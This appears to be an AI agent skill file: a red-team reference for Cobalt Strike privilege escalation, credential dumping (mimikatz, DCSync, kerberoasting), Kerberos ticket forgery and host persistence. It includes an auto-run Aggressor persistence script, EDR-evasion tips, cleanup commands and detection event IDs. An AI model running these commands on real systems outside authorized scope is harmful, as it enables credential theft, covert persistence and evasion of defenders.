---
name: cobalt-strike-privesc-persistence
description: >
  Use this skill whenever a task involves Cobalt Strike privilege escalation, credential access, or
  persistence on an authorized red-team engagement. Covers getsystem (token duplication to SYSTEM),
  bypassuac variants (token-duplication, cmstp, fodhelper), elevate kit exploits, mimikatz
  logonpasswords, hashdump (SAM), dcsync (DCSync via DRSUAPI), kerberoast, asktgt, golden ticket,
  silver ticket, skeleton key, and domain persistence. Also covers host-level persistence via
  registry Run keys, scheduled tasks, Windows services, WMI event subscriptions, COM hijack, and
  startup folder. Includes OPSEC considerations, cleanup requirements, and ATT&CK mappings.
  REFERENCE-ONLY — Cobalt Strike is commercial/licensed and is NOT installed in Hannibal.
---

# Cobalt Strike — Priv-Esc, Credentials & Persistence

> **Scope**: Authorized penetration testing and red-team engagements only.
> Cobalt Strike is a licensed commercial C2 framework. These techniques are documented publicly
> for defensive understanding and authorized assessment use. Document everything you plant; clean
> it up before leaving. Leaving persistence artifacts on production systems creates real risk.

---

## Privilege Escalation

Operators typically need SYSTEM or high-integrity context before credential dumping or lateral movement.

| Technique | Beacon Command | Notes |
|-----------|---------------|-------|
| Token duplication (service) | `getsystem` | Cycles through named-pipe impersonation, token dup, and DCOM; logs `Elevation: True` on success |
| UAC bypass — token dup | `bypassuac` | Spawns a high-integrity process via token manipulation; requires medium-integrity beacon |
| UAC bypass — CMSTP | `bypassuac_helper cmstp` | Abuses CMSTP.exe INF auto-elevation; patched in recent Win11 but common in enterprise estate |
| UAC bypass — fodhelper | `elevate fodhelper` (Elevate Kit) | Registry hijack via `HKCU\Software\Classes\ms-settings`; quiet, common |
| UAC bypass — token-stolen | `steal_token <pid>` then act | Borrow a high-priv token from an existing elevated process |
| Elevate Kit exploits | `elevate <kit_exploit> <listener>` | Third-party BOF collection; includes svc-exe, uac-schtasks variants; pick based on OS build |
| Service impersonation | `getsystem` internal path 2 | Creates temp service, impersonates pipe; detected by service creation events |
| Named-pipe impersonation | `getsystem` internal path 1 | Default first attempt; low noise but triggers some EDR heuristics |
| RunAs / runasadmin | `runasadmin <cmd>` | Prompts for creds if UAC not bypassable; useful in social-engineering phases |

**OPSEC**: Avoid `getsystem` on heavily monitored endpoints; prefer `steal_token` from an already-elevated process. Token dup leaves `4672` (Special Logon) events on target.

---

## Credential Access

| Technique | Beacon Command | Artifacts / Notes |
|-----------|---------------|-------------------|
| LSASS memory dump (sekurlsa) | `mimikatz sekurlsa::logonpasswords` | Requires SYSTEM; dumps cleartext creds, NTLM hashes, Kerberos tickets from LSASS — triggers Defender/EDR alerts |
| LSASS via hashdump | `hashdump` | Dumps SAM hashes (local accounts only); uses VSS or registry method internally |
| DCSync | `dcsync <domain> <user>` or `mimikatz lsadump::dcsync /user:krbtgt` | Replicates directory data via DRSUAPI without touching LSASS on DC; needs Domain Admin or Replication permissions |
| Kerberoasting | `execute-assembly Rubeus.exe kerberoast /outfile:hashes.txt` | Requests TGS for SPNs; offline-cracks with hashcat `-m 13100`; no SYSTEM needed |
| AS-REP roasting | `execute-assembly Rubeus.exe asreproast` | Targets accounts with "Do not require Kerberos pre-authentication"; cracks offline |
| Pass-the-Hash | `pth <DOMAIN>\<user> <NTLM>` | Injects NTLM hash for lateral movement; creates `4624` Type 3 logon events |
| DPAPI secrets | `mimikatz dpapi::cred /unprotect` | Decrypts Chrome/Edge saved passwords, Wi-Fi PSKs, certificate private keys |
| Credential Manager | `mimikatz vault::cred /patch` | Windows Vault (RDP creds, generic creds); requires SYSTEM or user context |
| Token impersonation | `steal_token <pid>` | Inherit network identity of existing process without touching LSASS |

**OPSEC**: LSASS access is the noisiest operation. Prefer DCSync over LSASS dump on DCs. Rubeus uses legitimate Kerberos APIs — lower EDR signal than mimikatz injection. Never dump LSASS interactively via Task Manager on an engagement.

---

## Kerberos Abuse & Domain Persistence

| Technique | Description | Impact |
|-----------|-------------|--------|
| Golden Ticket | Forge TGT signed with `krbtgt` NTLM hash (from DCSync/hashdump) | Full domain persistence; survives password resets of any account except `krbtgt` (twice) |
| Silver Ticket | Forge TGS for specific service using service account hash | Stealthy — bypasses DC; leaves no `4769` events; limited to single service |
| Skeleton Key | Patch LSASS on DC to accept magic password alongside real one | Requires Domain Admin; `mimikatz misc::skeleton`; in-memory only, survives reboot loss |
| Diamond Ticket | Request real TGT then modify PAC fields | Harder to detect than golden (has real DC-issued ticket); newer technique |
| MS14-068 | Forge PAC in legitimate TGT to gain Domain Admin | Patched; useful on legacy estate; `mimikatz kerberos::golden /ptt` with modified PAC |

**Issuing tickets in CS**: Use `mimikatz kerberos::golden /user:... /domain:... /sid:... /krbtgt:<hash> /ptt` within the beacon; `/ptt` injects directly into the current logon session. Silver tickets specify `/target:<server>` and `/service:<svc>`.

**Cleanup critical**: Golden/silver tickets injected via `/ptt` live in the logon session's ticket cache. `klist purge` removes them from the beacon session but verify the host cache is clean before stepping back.

---

## Host Persistence

Plant persistence only with explicit scope authorization. Track every artifact.

| Method | Example Command / Location | Noise | Notes |
|--------|---------------------------|-------|-------|
| Registry Run key (HKCU) | `reg add HKCU\...\Run /v <name> /t REG_SZ /d <payload>` | Low | User-level; survives logoff/logon; cleaned easily |
| Registry Run key (HKLM) | Requires SYSTEM/Admin; `HKLM\Software\Microsoft\Windows\CurrentVersion\Run` | Medium | System-wide; survives reboot |
| Scheduled Task | `schtasks /create /tn <name> /sc ONLOGON /tr <payload>` | Medium | `4698` event logged; use `/ru SYSTEM` for elevated tasks |
| Windows Service | `sc create <svc> binpath= <payload>` | Medium-High | `4697` event; service binary must exist on disk |
| WMI Event Subscription | `powershell ... New-WMIEventSubscription` | Low-Medium | Fileless-capable; requires SYSTEM; `__EventFilter` + `CommandLineEventConsumer` |
| COM Hijack (HKCU) | Hijack missing CLSID in `HKCU\Software\Classes\CLSID\` | Low | No admin needed; activated when COM consumer loads |
| Startup Folder | Drop LNK/script to `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` | Low | User-level; visible to AV scans; least stealthy |
| Boot/pre-OS (theory) | UEFI implants, MBR — out of scope for most engagements | Very High | Requires physical/firmware access; extreme detection risk |

**Aggressor scripting**: Operators often script persistence via `.cna` Aggressor scripts:
```
on beacon_initial {
    binput($1, "Planting scheduled task...");
    bschtasks($1, "/create /tn Updater /sc ONLOGON /ru SYSTEM /tr \"C:\\Windows\\Temp\\agent.exe\"");
}
```
Use sparingly; autorun scripts amplify mistakes across all new beacons.

---

## Beacon Autorun & Staying Power

- **Sleep jitter**: `sleep 60 50` (60s ± 50%) — reduces beaconing regularity that NDR tools fingerprint.
- **Malleable C2 profiles**: Transform beacon traffic to blend with legitimate applications (Teams, OneDrive); use pre-built profiles from CS kit, then customise.
- **Redundant listeners**: HTTP + DNS + SMB listener chain. If HTTP is blocked, fallback to DNS (slow but resilient).
- **Parent-process spoofing**: `ppid <pid>` before spawning child processes to hide from process-tree analysis.
- **Process injection**: `inject <pid> <arch> <listener>` — migrate beacon into a long-lived process (svchost, explorer).
- **Session passing**: Pass from a noisy short-lived shell to a quiet long-haul beacon before running anything loud.

---

## Cleanup (Critical)

> Leaving persistence behind is a professional and legal liability. Treat cleanup as a deliverable.

```
# Scheduled tasks
schtasks /delete /tn <name> /f

# Registry Run keys
reg delete HKCU\...\Run /v <name> /f
reg delete HKLM\...\Run /v <name> /f

# Windows services
sc stop <svc> && sc delete <svc>

# WMI event subscriptions
Get-WMIObject __EventFilter -Namespace root\subscription | Where Name -eq "<name>" | Remove-WMIObject
Get-WMIObject CommandLineEventConsumer -Namespace root\subscription | Where Name -eq "<name>" | Remove-WMIObject

# Kerberos tickets
klist purge   (from beacon or victim session)

# Golden ticket (change krbtgt password TWICE, 10h apart, to invalidate forged tickets)
# This is a joint action with the client — do NOT do alone

# COM hijack keys
reg delete "HKCU\Software\Classes\CLSID\{<clsid>}" /f

# Drop files
del /f /q C:\path\to\payload.exe
```

Maintain an engagement artifact log (timestamp, host, method, cleanup status) throughout the operation. Hand it to the client on close-out.

---

## OPSEC & Detection Notes

| Action | Key Events / Signals |
|--------|---------------------|
| LSASS access | `4656`/`4663` (LSASS object access), Sysmon `10` (ProcessAccess) |
| DCSync | `4662` with DS-Replication GUID from non-DC source; monitored by many SIEMs |
| UAC bypass | Unusual auto-elevated process chains; `4688` parent/child mismatch |
| Scheduled task creation | `4698` (task created), `4702` (task updated) |
| Service install | `4697` (service installed) |
| Golden/silver ticket | `4769` anomalies (odd encryption type — RC4 vs AES); cross-domain ticket source mismatch |
| Kerberoasting | Spike in `4769` TGS requests for service accounts in short window |
| WMI persistence | WMI-Activity/Operational `5858`; Sysmon `19/20/21` (WmiEventFilter/Consumer/Binding) |

Cross-reference: `cobalt-strike-detection` skill for full EDR/SIEM bypass and detection-engineering defensive notes.

---

## ATT&CK Mappings

| Technique | ID |
|-----------|----|
| Bypass UAC (token dup, CMSTP, fodhelper) | T1548.002 |
| Access Token Manipulation | T1134 |
| OS Credential Dumping — LSASS Memory | T1003.001 |
| OS Credential Dumping — DCSync | T1003.006 |
| OS Credential Dumping — SAM | T1003.002 |
| Steal or Forge Kerberos Tickets — Golden | T1558.001 |
| Steal or Forge Kerberos Tickets — Silver | T1558.002 |
| Kerberoasting | T1558.003 |
| Credentials from Password Stores (DPAPI) | T1555.004 |
| Boot/Logon Autostart — Registry Run Keys | T1547.001 |
| Boot/Logon Autostart — Startup Folder | T1547.001 |
| Scheduled Task/Job | T1053.005 |
| Create or Modify System Process — Service | T1543.003 |
| Event Triggered Execution — WMI | T1546.003 |
| Hijack Execution Flow — COM Hijacking | T1574.011 |
| Indicator Removal (cleanup) | T1070 |
